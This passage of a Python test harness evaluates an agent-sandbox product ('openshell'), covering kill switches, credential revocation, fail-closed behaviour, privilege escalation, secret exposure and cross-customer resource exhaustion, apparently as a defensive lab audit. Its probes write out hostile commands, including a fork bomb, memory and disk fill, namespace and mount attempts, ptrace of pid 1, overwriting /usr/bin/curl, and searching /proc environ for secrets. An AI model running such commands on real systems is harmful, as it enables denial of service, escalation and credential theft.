    create_sandbox(K, "customer-a.yaml")
    sx(K, "sleep 1000 >/dev/null 2>&1 & setsid sh -c 'while :; do :; done' >/dev/null 2>&1 & echo started")
    p = stream(K, IN, 9000, 60)
    time.sleep(3)
    wl, sup = workload_of(K), supervisor_of(K)
    t0 = time.time()
    rc_k, out_k = sh(["podman", "kill", wl, sup], timeout=30)
    t_k = time.time()
    _, alive = sh(["podman", "ps", "--format", "{{.Names}}"])
    time.sleep(2)
    last, n = last_data("target-in", t0 - 3)
    p.kill()
    kill_ms = round((t_k - t0) * 1000)
    kill_last = None if last is None else round((last - t0) * 1000)
    ok_k = rc_k == 0 and wl not in alive and kill_ms <= 5000 and (kill_last is None or kill_last <= 5000)
    metrics["podman_kill_ms"] = kill_ms
    metrics["podman_kill_stream_last_data_ms"] = kill_last
    notes.append(f"additional layer `podman kill` (SIGKILL workload + supervisor): {kill_ms} ms, "
                 f"last stream data {kill_last} ms after trigger")
    event("S24", K, "killswitch.process", f"sandbox/{K}", "podman kill", "deny" if ok_k else "allow", "deny",
          "process termination via runtime", latency_ms=kill_ms)
    sh(["openshell", "sandbox", "delete", K], timeout=60)
    verdict = "PASS" if ok else ("PASS+LAYER" if ok_k else "FAIL")
    record("S24", "Kill switch: process termination <= 5 s", verdict, notes, "Process termination", metrics)


def s25():
    notes, metrics = [], {}
    create_sandbox(K, "customer-a.yaml", providers=["prov-a"])
    loop = ("i=0; while [ $i -lt 400 ]; do curl -s -m2 -o /dev/null "
            "-H \"Authorization: Bearer $LAB_API_TOKEN_A\" http://in.lab.test:8080/api/S25-$i; "
            "i=$((i+1)); sleep 0.05; done")
    p = bg(K, loop)
    time.sleep(4)
    t0 = time.time()
    rc, out = sh(["openshell", "sandbox", "provider", "detach", K, "prov-a", "--wait"], timeout=60)
    t_ack = time.time()
    time.sleep(8)
    rows = [r for r in target_log("target-in", t0 - 4) if "/api/S25-" in (r.get("path") or "")]
    with_secret = [r for r in rows if "REAL-SECRET-A" in (r.get("authorization") or "")]
    last_secret = max((r["ts"] for r in with_secret), default=None)
    after = [r for r in with_secret if r["ts"] > t0]
    metrics["detach_ack_ms"] = round((t_ack - t0) * 1000)
    metrics["running_process_secret_last_seen_after_trigger_ms"] = (
        None if last_secret is None else round((last_secret - t0) * 1000))
    running_ok = not after or (last_secret - t0) <= 5
    notes.append(f"detach rc={rc} ack {metrics['detach_ack_ms']} ms; running loop: "
                 f"{len(with_secret)} requests carried the real secret, last "
                 f"{metrics['running_process_secret_last_seen_after_trigger_ms']} ms after trigger")
    p.kill()
    # new process after detach
    t1 = time.time()
    sx(K, curl("http://in.lab.test:8080/api/S25-new", "-H \"Authorization: Bearer $LAB_API_TOKEN_A\""))
    time.sleep(1)
    new = [r for r in target_log("target-in", t1) if "/api/S25-new" in (r.get("path") or "")
           and "REAL-SECRET-A" in (r.get("authorization") or "")]
    notes.append(f"new process after detach: secret {'STILL INJECTED' if new else 'not injected'}")
    # provider delete as stronger revocation
    sh(["openshell", "sandbox", "provider", "attach", K, "prov-a", "--wait"], timeout=60)
    p = bg(K, loop)
    time.sleep(4)
    t2 = time.time()
    rcd, outd = sh(["openshell", "provider", "update", "prov-a", "--credential",
                    "LAB_API_TOKEN_A=ROTATED-A-000"], timeout=60)
    time.sleep(8)
    rows = [r for r in target_log("target-in", t2) if "/api/S25-" in (r.get("path") or "")]
    old_after = [r for r in rows if "REAL-SECRET-A" in (r.get("authorization") or "")]
    rotated = [r for r in rows if "ROTATED-A" in (r.get("authorization") or "")]
    last_old = max((r["ts"] for r in old_after), default=None)
    metrics["rotate_old_secret_last_seen_ms"] = None if last_old is None else round((last_old - t2) * 1000)
    notes.append(f"credential rotation (provider update rc={rcd}): old secret used {len(old_after)} times after, "
                 f"last {metrics['rotate_old_secret_last_seen_ms']} ms; rotated value seen {len(rotated)} times")
    p.kill()
    sh(["openshell", "provider", "update", "prov-a", "--credential", "LAB_API_TOKEN_A=REAL-SECRET-A-7f3e9c"])
    # (c) additional layer: cut the sandbox's egress (nftables) at the same moment as the detach
    create_sandbox(K, "customer-a.yaml", providers=["prov-a"])
    p = bg(K, loop)
    time.sleep(4)
    t5 = time.time()
    rc_l, _ = nft_block(K)
    sh(["openshell", "sandbox", "provider", "detach", K, "prov-a", "--wait"], timeout=60)
    time.sleep(3)
    rows = [r for r in target_log("target-in", t5 - 4) if "/api/S25-" in (r.get("path") or "")
            and "REAL-SECRET-A" in (r.get("authorization") or "")]
    last_l = max((r["ts"] for r in rows), default=None)
    layer_ms = None if last_l is None else round((last_l - t5) * 1000)
    nft_unblock()
    p.kill()
    metrics["layer_nft_plus_detach_last_secret_ms"] = layer_ms
    ok_layer = rc_l == 0 and (layer_ms is None or layer_ms <= 5000)
    notes.append(f"additional layer nftables cut + detach: last request with the secret {layer_ms} ms after trigger")
    ok = running_ok and not new
    event("S25", K, "killswitch.credential", "in.lab.test:8080", "provider detach",
          "deny" if ok else "allow", "deny", "credential revocation",
          latency_ms=metrics["running_process_secret_last_seen_after_trigger_ms"])
    verdict = "PASS" if ok else ("PASS+LAYER" if ok_layer and not new else "FAIL")
    record("S25", "Kill switch: credential revocation <= 5 s", verdict, notes,
           "Credential/token revocation", metrics)


def prober(sb, tag, n=400):
    """Detached loop inside the sandbox: in-scope and out-of-scope request every ~0.2 s."""
    sx(sb, "setsid nohup sh -c 'i=0; while [ $i -lt %d ]; do "
           "curl -s -m1 -o /dev/null http://%s:8080/%s-in-$i; "
           "curl -s -m1 -o /dev/null http://%s:8080/%s-out-$i; i=$((i+1)); sleep 0.2; done' "
           ">/dev/null 2>&1 & echo started" % (n, IN, tag, OUT, tag))


def tagged(target, tag, since, until=None):
    return [r for r in target_log(target, since, until) if (r.get("path") or "").startswith(f"/{tag}-")]


def s26():
    notes, metrics, oks = [], {}, []
    # (1) kill the supervisor (the proxy) while the agent keeps sending traffic
    create_sandbox(K, "customer-a.yaml")
    prober(K, "S26a")
    p = stream(K, IN, 9000, 40)
    time.sleep(3)
    before = len(tagged("target-in", "S26a", time.time() - 3))
    wl, sup = workload_of(K), supervisor_of(K)
    t0 = time.time()
    sh(["podman", "kill", sup])
    time.sleep(5)
    last, _ = last_data("target-in", t0 - 3)
    in_after = tagged("target-in", "S26a", t0 + 1)
    out_any = tagged("target-out", "S26a", t0 - 5)
    rc_x, out_x = sh(["podman", "exec", wl, "/bin/sh", "-c", f"curl -s -m3 http://{OUT}:8080/S26a-exec"], timeout=20)
    stream_ms = None if last is None else round((last - t0) * 1000)
    ok1 = before > 0 and not in_after and not out_any and (last is None or last - t0 <= 1)
    oks.append(ok1)
    metrics["supervisor_kill_stream_last_data_ms"] = stream_ms
    _, ps = sh(["podman", "ps", "-a", "--format", "{{.Names}} {{.Status}}"])
    state = "; ".join(l.split(" ", 1)[1] for l in ps.splitlines() if wl in l)
    notes.append(f"supervisor killed: in-scope requests before {before}, after kill {len(in_after)}; out-of-scope "
                 f"delivered {len(out_any)}; established stream last data {stream_ms} ms after kill; "
                 f"workload state: {state}")
    event("S26", K, "enforcement.health", "supervisor", "kill supervisor", "deny" if ok1 else "allow", "deny",
          "fail-closed on proxy crash", latency_ms=stream_ms)
    p.kill()
    # process started outside the supervisor (runtime exec) has no network path at all
    create_sandbox(K, "customer-a.yaml")
    t1 = time.time()
    rc_x, out_x = sh(["podman", "exec", workload_of(K), "/bin/sh", "-c",
                      f"curl -s -m3 -o /dev/null -w '%{{http_code}}' http://{IN}:8080/S26b-in"], timeout=20)
    time.sleep(1)
    ok_x = not tagged("target-in", "S26b", t1)
    oks.append(ok_x)
    notes.append(f"process started via runtime exec (outside the supervisor): in-scope request delivered: "
                 f"{not ok_x} (rc={rc_x})")
    # (2) gateway crash (SIGKILL): sandboxes keep running without the control plane
    prober(K, "S26c")
    time.sleep(3)
    pid = sh("systemctl --user show -p MainPID --value openshell-gateway")[1]
    t2 = time.time()
    sh(["kill", "-9", pid])
    time.sleep(1)
    rc_pol, _ = sh(["openshell", "policy", "set", K, "--policy", os.path.join(POL, "kill.yaml"),
                    "--yes", "--wait", "--timeout", "3"], timeout=15)
    t4 = time.time()
    rc_l, _ = nft_block(K)
    time.sleep(1.5)
    t4b = time.time()
    in_after_layer = tagged("target-in", "S26c", t4 + 0.5, t4b)
    nft_unblock()
    in_during = tagged("target-in", "S26c", t2 + 0.5, t4)
    for _ in range(30):
        if "Connected" in sh("openshell status")[1]:
            break
        time.sleep(1)
    t5 = time.time()
    time.sleep(6)
    out_during = tagged("target-out", "S26c", t2 - 3)
    in_after_restart = tagged("target-in", "S26c", t5)
    _, phase = sh(["openshell", "sandbox", "list"])
    ok2 = not out_during and rc_l == 0 and not in_after_layer
    oks.append(ok2)
    metrics["killswitch_policy_available_while_gateway_down"] = rc_pol == 0
    metrics["gateway_restart_s"] = round(t5 - t2, 1)
    notes.append(f"gateway crash (SIGKILL): sandbox kept enforcing; in-scope delivered while down "
                 f"{len(in_during)}, out-of-scope delivered {len(out_during)}; OpenShell kill switch (policy set) "
                 f"while down: {'worked' if rc_pol == 0 else 'UNAVAILABLE'}; nftables layer while down: "
                 f"{'cut traffic' if rc_l == 0 and not in_after_layer else 'failed'}; gateway back after "
                 f"{metrics['gateway_restart_s']} s (systemd restart); in-scope after restart "
                 f"{len(in_after_restart)}; sandbox phase after restart: "
                 f"{' '.join(l.split()[-1] for l in phase.splitlines() if l.startswith(K))}")
    # (3) graceful gateway stop: OpenShell stops every sandbox, restores them on start
    t6 = time.time()
    sh("systemctl --user stop openshell-gateway", timeout=60)
    stopped = None
    for _ in range(100):
        if not any(f"--{K}-" in x for x in sh("podman ps --format '{{.Names}}'")[1].split()):
            stopped = time.time()
            break
        time.sleep(0.1)
    sh("systemctl --user start openshell-gateway")
    for _ in range(30):
        if "Connected" in sh("openshell status")[1]:
            break
        time.sleep(1)
    time.sleep(6)
    out_restart = tagged("target-out", "S26c", t6)
    ok3 = not out_restart
    oks.append(ok3)
    restored = any(f"--{K}-" in x for x in sh("podman ps --format '{{.Names}}'")[1].split())
    notes.append(f"graceful gateway stop: sandbox containers stopped after "
                 f"{'n/a' if stopped is None else round((stopped - t6) * 1000)} ms; out-of-scope delivered "
                 f"across stop/start {len(out_restart)}; sandbox restored on gateway start: {restored}")
    event("S26", K, "enforcement.health", "gateway", "stop and restart gateway", "deny" if ok2 and ok3 else "allow",
          "deny", "enforcement continues without control plane")
    record("S26", "Fail-closed", "PASS" if all(oks) else "FAIL", notes, "Fail-closed", metrics)


def s27():
    notes, oks = [], []
    for pol, expect in (("audit-mode.yaml", "allow"), ("enforce-mode.yaml", "deny")):
        create_sandbox(K, pol)
        ok, note = attempt("S27", K, f"POST to read-only endpoint under {pol}",
                           curl("http://in.lab.test:8080/echo?S27" + pol[0], "-X POST -d data"),
                           "in.lab.test:8080", expect, ["target-in"], "/echo?S27" + pol[0])
        oks.append(ok)
        notes.append(note)
    notes.append("audit mode forwards violating requests (documented default); Policy Engine must always emit "
                 "`enforcement: enforce`")
    rc, out = sh("openshell sandbox create --name s27-default --from %s --detach --no-tty" % IMAGE, timeout=120)
    _, dpol = sh(["openshell", "policy", "get", "s27-default", "--full"])
    sh(["openshell", "sandbox", "delete", "s27-default"])
    notes.append("default sandbox policy landlock.compatibility: " +
                 ("best_effort (fail-open)" if "best_effort" in dpol else "hard_requirement"))
    record("S27", "Unsafe configuration defaults", "FINDING" if all(oks) else "FAIL", notes, "Fail-closed")


def s28():
    rc, out = sx(A, "head -c 4096 /dev/urandom | base64 > /tmp/d; " +
                 curl(f"http://{IN}:8080/echo?S28", "-X POST --data-binary @/tmp/d"))
    got = hits(["target-in"], time.time() - 8, marker="/echo?S28")
    size = got[0]["body_len"] if got else 0
    event("S28", A, "network.connect", "in.lab.test:8080", "POST arbitrary data to allowed endpoint",
          "allow" if got else "deny", "allow", "observation: allowed endpoint accepts arbitrary payload",
          bytes=size)
    record("S28", "Exfiltration through an allowed endpoint (observation)", "OBSERVED",
           [f"{size} bytes of arbitrary data accepted by an allowed endpoint; egress control cannot stop "
            "this, only L7 rules (method/path) narrow it"])


def s29():
    run_checks("S29", "Privilege escalation", [
        lambda: check("S29", A, "no_new_privs and seccomp active", "grep -E 'NoNewPrivs|Seccomp:' /proc/self/status",
                      lambda rc, o: "NoNewPrivs:\t1" in o and "Seccomp:\t2" in o, "process.exec", "self",
                      "inspect"),
        lambda: check("S29", A, "unshare user namespace", "unshare -Ur id", lambda rc, o: rc != 0,
                      "process.exec", "unshare", "exec"),
        lambda: check("S29", A, "mount tmpfs", "mkdir -p /tmp/m && mount -t tmpfs none /tmp/m",
                      lambda rc, o: rc != 0, "process.exec", "mount", "exec"),
        lambda: check("S29", A, "ptrace another process", "python3 -c \"import ctypes,os; "
                      "l=ctypes.CDLL(None); r=l.ptrace(16, 1, 0, 0); print(r); exit(0 if r==0 else 1)\"",
                      lambda rc, o: rc != 0, "process.exec", "pid 1", "ptrace attach"),
        lambda: check("S29", A, "setuid binaries usable", "find / -xdev -perm -4000 -type f 2>/dev/null | head; "
                      "su -c id root </dev/null", lambda rc, o: rc != 0, "process.exec", "setuid", "exec"),
        lambda: check("S29", A, "running as non-root", "id -u", lambda rc, o: o.strip() != "0",
                      "process.exec", "self", "identity"),
    ], "File access")


def s30():
    run_checks("S30", "Replace an allowed binary", [
        lambda: check("S30", A, "overwrite /usr/bin/curl", "cp /bin/true /usr/bin/curl",
                      lambda rc, o: rc != 0, "file.access", "/usr/bin/curl", "write"),
        lambda: attempt("S30", A, "copy of allowed binary under new path is not authorized",
                        "cp /usr/bin/curl /tmp/c2 && /tmp/c2 -s -m5 -o /dev/null "
                        f"http://{IN}:8080/S30", f"{IN}:8080", "deny", ["target-in"], "/S30"),
    ], "Bypass (DNS, IPv6, redirect)")


def s31():
    run_checks("S31", "Real secrets inside the sandbox", [
        lambda: check("S31", A, "environment holds only placeholders", "env | grep LAB_API",
                      lambda rc, o: "openshell:resolve" in o and "REAL-SECRET" not in o, "file.access", "env",
                      "read env"),
        lambda: check("S31", A, "secret value absent from /proc and files",
                      # the [T] keeps the search pattern itself from matching its own command line
                      "cat /proc/*/environ /proc/*/cmdline 2>/dev/null | tr '\\0' '\\n' | grep -c 'REAL-SECRE[T]'; "
                      "grep -rIl --exclude-dir=proc --exclude-dir=sys 'REAL-SECRE[T]' / 2>/dev/null | head -3",
                      lambda rc, o: o.strip().splitlines()[0] == "0" and len(o.strip().splitlines()) == 1,
                      "file.access", "/", "search for secret"),
        lambda: check("S31", A, "secret is injected on the wire only for the bound endpoint",
                      curl("http://in.lab.test:8080/api/S31", "-H \"Authorization: Bearer $LAB_API_TOKEN_A\""),
                      lambda rc, o: any("REAL-SECRET-A" in (r.get("authorization") or "")
                                        for r in hits(["target-in"], time.time() - 10, marker="/api/S31")),
                      "network.connect", "in.lab.test:8080", "use credential", expect="allow"),
    ], "Cross-customer isolation")


def s32():
    notes, metrics = [], {}
    create_sandbox(K, "customer-a.yaml", extra=["--memory", "512Mi", "--cpu", "1"])
    # customer B keeps calling its API (bound path) during every phase of the attack in sandbox K
    probe = ("i=0; ok=0; while [ $i -lt 90 ]; do c=$(curl -s -m2 -o /dev/null -w '%{http_code}' "
             "http://shared.lab.test:8080/api/S32-$i); [ \"$c\" = 200 ] && ok=$((ok+1)); i=$((i+1)); sleep 0.5; "
             "done; echo ok=$ok")
    pb = bg(B, probe)
    time.sleep(2)
    _, mem = sx(K, "python3 -c \"b=bytearray(2*1024**3); print('allocated 2GiB')\" 2>&1 | tail -1", timeout=60)
    # /dev/zero is not readable under the sandbox's Landlock policy, so write zeros from Python
    _, disk = sx(K, "python3 -c \"import os\nf=open('/tmp/fill','wb')\nfor _ in range(2048): f.write(bytes(1048576))\n"
                    "f.close(); print('wrote', os.path.getsize('/tmp/fill')//1048576, 'MiB')\" 2>&1 | tail -1; "
                    "rm -f /tmp/fill", timeout=180)
    t_fork = time.time()
    _, fork = sx(K, "timeout -s KILL 15 sh -c 'f(){ f|f& }; f' >/dev/null 2>&1; echo forked", timeout=30)
    _, procs = sh(f"podman top {workload_of(K)} pid 2>/dev/null | wc -l")
    out_b = pb.communicate(timeout=120)[0]
    m = re.search(r"ok=(\d+)", out_b)
    ok_b = int(m.group(1)) if m else 0
    gw = "Connected" in sh("openshell status")[1]
    _, limits = sh(f"podman inspect {workload_of(K)} "
                   "--format '{{.HostConfig.Memory}} {{.HostConfig.NanoCpus}} {{.HostConfig.PidsLimit}}'")
    sh(["openshell", "sandbox", "delete", K], timeout=60)
    metrics.update({"customer_b_success": f"{ok_b}/90", "gateway_connected": gw, "limits": limits,
                    "processes_after_fork_bomb": procs.strip()})
    notes.append(f"memory hog (2 GiB with 512Mi limit): {mem.strip()[-80:]!r}")
    notes.append(f"disk fill 2 GiB in /tmp: {disk.strip()[-100:]!r}"
                 + (" (no per-sandbox disk quota)" if "2048 MiB" in disk else ""))
    notes.append(f"fork bomb 15 s: processes in the sandbox afterwards {procs.strip()} (pids limit applies)")
    notes.append(f"customer B API calls during the attack: {ok_b}/90 succeeded; gateway connected: {gw}; "
                 f"container limits (memory bytes, nanocpus, pids): {limits}")
    ok = ok_b >= 81 and gw
    event("S32", K, "process.exec", f"sandbox/{K}", "resource exhaustion", "deny" if ok else "allow", "deny",
          "other customers unaffected", customer_b_success=f"{ok_b}/90")
    record("S32", "Resource exhaustion across customers", "PASS" if ok else "FAIL", notes,
           "Cross-customer isolation", metrics)


ORDER = [s01, s02, s03, s04, s05, s06, s07, s08, s09, s10, s11, s12, s13, s14, s15, s16, s17, s18,
         s19, s20, s21, s22, s28, s29, s30, s31, s33, s27, s32, s23, s24, s25, s26]


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--out", default=os.path.join(HERE, "results"))
    ap.add_argument("--only", default="")
    args = ap.parse_args()
    only = {x.strip().upper() for x in args.only.split(",") if x.strip()}
    os.makedirs(args.out, exist_ok=True)
    started = now_iso()
    print("creating sandboxes for customer A and B", flush=True)
    create_sandbox(A, "customer-a.yaml", providers=["prov-a"])
    create_sandbox(B, "customer-b.yaml", providers=["prov-b"])
    for sb, url in ((A, f"http://{IN}:8080/warm"), (B, f"http://{SHARED}:8080/warm")):
        sx(sb, curl(url))
    for fn in ORDER:
        sid = fn.__name__.upper()
        if only and sid not in only:
            continue
        try:
            fn()
        except Exception as e:  # keep going; an errored scenario is reported, never silently passed
            record(sid, fn.__doc__ or sid, "ERROR", [f"{type(e).__name__}: {e}"])
    for sb in (A, B, K):
        sh(["openshell", "sandbox", "delete", sb])
    _, ver = sh(["openshell", "--version"])
    summary = {"started": started, "finished": now_iso(), "openshell": ver, "results": RESULTS}
    with open(os.path.join(args.out, "summary.json"), "w") as f:
        json.dump(summary, f, indent=2)
    with open(os.path.join(args.out, "events.jsonl"), "w") as f:
        for e in EVENTS:
            f.write(json.dumps(e) + "\n")
    counts = {}
    for r in RESULTS:
        counts[r["verdict"]] = counts.get(r["verdict"], 0) + 1
    print("summary:", counts, flush=True)


if __name__ == "__main__":
    sys.exit(main())
